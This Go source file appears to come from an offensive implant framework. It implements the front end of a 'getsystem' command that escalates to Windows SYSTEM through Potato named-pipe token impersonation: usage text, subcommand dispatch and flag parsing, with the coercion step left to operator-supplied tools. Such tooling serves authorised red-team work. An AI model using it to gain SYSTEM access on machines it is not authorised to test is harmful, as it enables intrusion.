//go:build !nocap_bof

package command

import (
	"context"
	"fmt"
	"strconv"
	"strings"
)

// GetSystemCommand is the Windows local-privilege-escalation entry point built on
// the "Potato" named-pipe IMPERSONATION primitive (pkg/bof/potatobof).
//
// SCOPE — READ THIS. A Potato is two halves: COERCION (make a SYSTEM service
// authenticate to a named pipe you own) and IMPERSONATION (accept it, steal the
// token, start a process as SYSTEM). Only the IMPERSONATION half ships in-tree;
// the coercion half is deliberately NOT built in, because its arguments/structs
// cannot be validated off Windows and an unverifiable coercer that "looks right"
// and silently does nothing is the exact failure mode this tree treats as a bug
// (pitfall 15). Coercion comes from an operator-supplied primitive — an upstream
// PrintSpoofer/GodPotato/SweetPotato/RoguePotato binary or BOF, or any local
// SYSTEM service you can make connect to the pipe — catalogued in the armory.
//
//	detect    read-only: token, elevation, privileges, and which method applies.
//	selftest  run the BOF self-test end-to-end on THIS host (no exploit, no
//	          privilege change) to prove the impersonation primitive works.
//	run       own a pipe and impersonate the next client; the caller supplies the
//	          --cmd to run as that client.
type GetSystemCommand struct{}

func NewGetSystemCommand() *GetSystemCommand { return &GetSystemCommand{} }

func (c *GetSystemCommand) Name() string { return "getsystem" }

func (c *GetSystemCommand) Description() string {
	return "Windows priv-esc to SYSTEM via the Potato named-pipe impersonation primitive (in-tree BOF; coercion is operator-supplied)"
}

const getSystemUsage = "usage: getsystem <detect|selftest|run> [flags]\n" +
	"  detect                                       probe token/privileges + which method applies (default, read-only)\n" +
	"  selftest                                     prove the impersonation primitive on THIS host (no exploit)\n" +
	"  run --pipe <name> [--cmd '<command>'] [--timeout <sec>]\n" +
	"                                               own the pipe and impersonate the next client\n" +
	"                                               (the COERCION that connects it is OPERATOR-supplied)\n" +
	"  --method <m>                                 impersonate (in-tree, default); spooler|godpotato|sweetpotato|\n" +
	"                                               printspoofer are named but NOT built in (armory/operator)\n" +
	"  --timeout <sec>                              connect wait, clamped to [5,300] (default 30)\n" +
	"Windows x64 only. The impersonation half is in-tree; the coercion half is not."

func (c *GetSystemCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) == 0 {
		return getSystemDetect()
	}
	switch strings.ToLower(toks[0]) {
	case "detect", "scan":
		return getSystemDetect()
	case "selftest", "test":
		return getSystemSelfTest()
	case "run", "exploit":
		return getSystemRun(toks[1:])
	case "help", "-h", "--help":
		return getSystemUsage, nil
	default:
		return "", fmt.Errorf("unknown getsystem subcommand %q\n%s", toks[0], getSystemUsage)
	}
}

// getSystemOptions is the parsed `run` form, shared by both platform files.
type getSystemOptions struct {
	Method  string
	Pipe    string
	Cmd     string
	Timeout int
}

func getSystemRun(toks []string) (string, error) {
	opts, err := parseGetSystemRun(toks)
	if err != nil {
		return "", err
	}
	return platformGetSystemRun(opts)
}

// parseGetSystemRun is pure so it is testable on every platform; the platform
// file only EXECUTES the parsed result, it does not parse.
func parseGetSystemRun(toks []string) (getSystemOptions, error) {
	var opts getSystemOptions
	for i := 0; i < len(toks); i++ {
		t := toks[i]
		switch {
		case t == "--pipe" || t == "-pipe":
			if i+1 >= len(toks) {
				return opts, fmt.Errorf("--pipe requires a value")
			}
			i++
			opts.Pipe = toks[i]
		case strings.HasPrefix(t, "--pipe="):
			opts.Pipe = strings.TrimPrefix(t, "--pipe=")
		case t == "--method" || t == "-method":
			if i+1 >= len(toks) {
				return opts, fmt.Errorf("--method requires a value")
			}
			i++
			opts.Method = strings.ToLower(toks[i])
		case strings.HasPrefix(t, "--method="):
			opts.Method = strings.ToLower(strings.TrimPrefix(t, "--method="))
		case t == "--timeout" || t == "-timeout":
			if i+1 >= len(toks) {
				return opts, fmt.Errorf("--timeout requires a value")
			}
			i++
			n, err := strconv.Atoi(toks[i])
			if err != nil || n <= 0 {
				return opts, fmt.Errorf("invalid --timeout %q", toks[i])
			}
			opts.Timeout = n
		case strings.HasPrefix(t, "--timeout="):
			n, err := strconv.Atoi(strings.TrimPrefix(t, "--timeout="))
			if err != nil || n <= 0 {
				return opts, fmt.Errorf("invalid --timeout value")
			}
			opts.Timeout = n
		case t == "--cmd" || t == "-cmd" || strings.HasPrefix(t, "--cmd="):
			if strings.HasPrefix(t, "--cmd=") {
				opts.Cmd = strings.TrimPrefix(t, "--cmd=")
			} else {
				if i+1 >= len(toks) {
					return opts, fmt.Errorf("--cmd requires a value")
				}
				i++
				opts.Cmd = toks[i]
			}
			// The controller re-flattens a quoted command into one string on the
			// wire (`--cmd 'cmd /c whoami'` arrives as four tokens), so keep
			// absorbing words until the next RECOGNISED flag. This is the same
			// convention `privesc exploit` uses, so `--cmd cmd /c whoami` works
			// without quoting. Put any --timeout/--pipe BEFORE --cmd.
			for i+1 < len(toks) && !isGetSystemFlag(toks[i+1]) {
				i++
				opts.Cmd += " " + toks[i]
			}
		default:
			return opts, fmt.Errorf("unexpected argument %q\n%s", t, getSystemUsage)
		}
	}
	if opts.Pipe == "" {
		return opts, fmt.Errorf("run needs --pipe <name> (the pipe an external coercer will connect to)\n%s", getSystemUsage)
	}
	return opts, nil
}

// isGetSystemFlag reports whether t is one of `run`'s own flags, so a multi-word
// --cmd value stops absorbing at the next flag instead of swallowing it.
func isGetSystemFlag(t string) bool {
	switch t {
	case "--pipe", "-pipe", "--cmd", "-cmd", "--method", "-method", "--timeout", "-timeout":
		return true
	}
	return strings.HasPrefix(t, "--pipe=") || strings.HasPrefix(t, "--cmd=") ||
		strings.HasPrefix(t, "--method=") || strings.HasPrefix(t, "--timeout=")
}
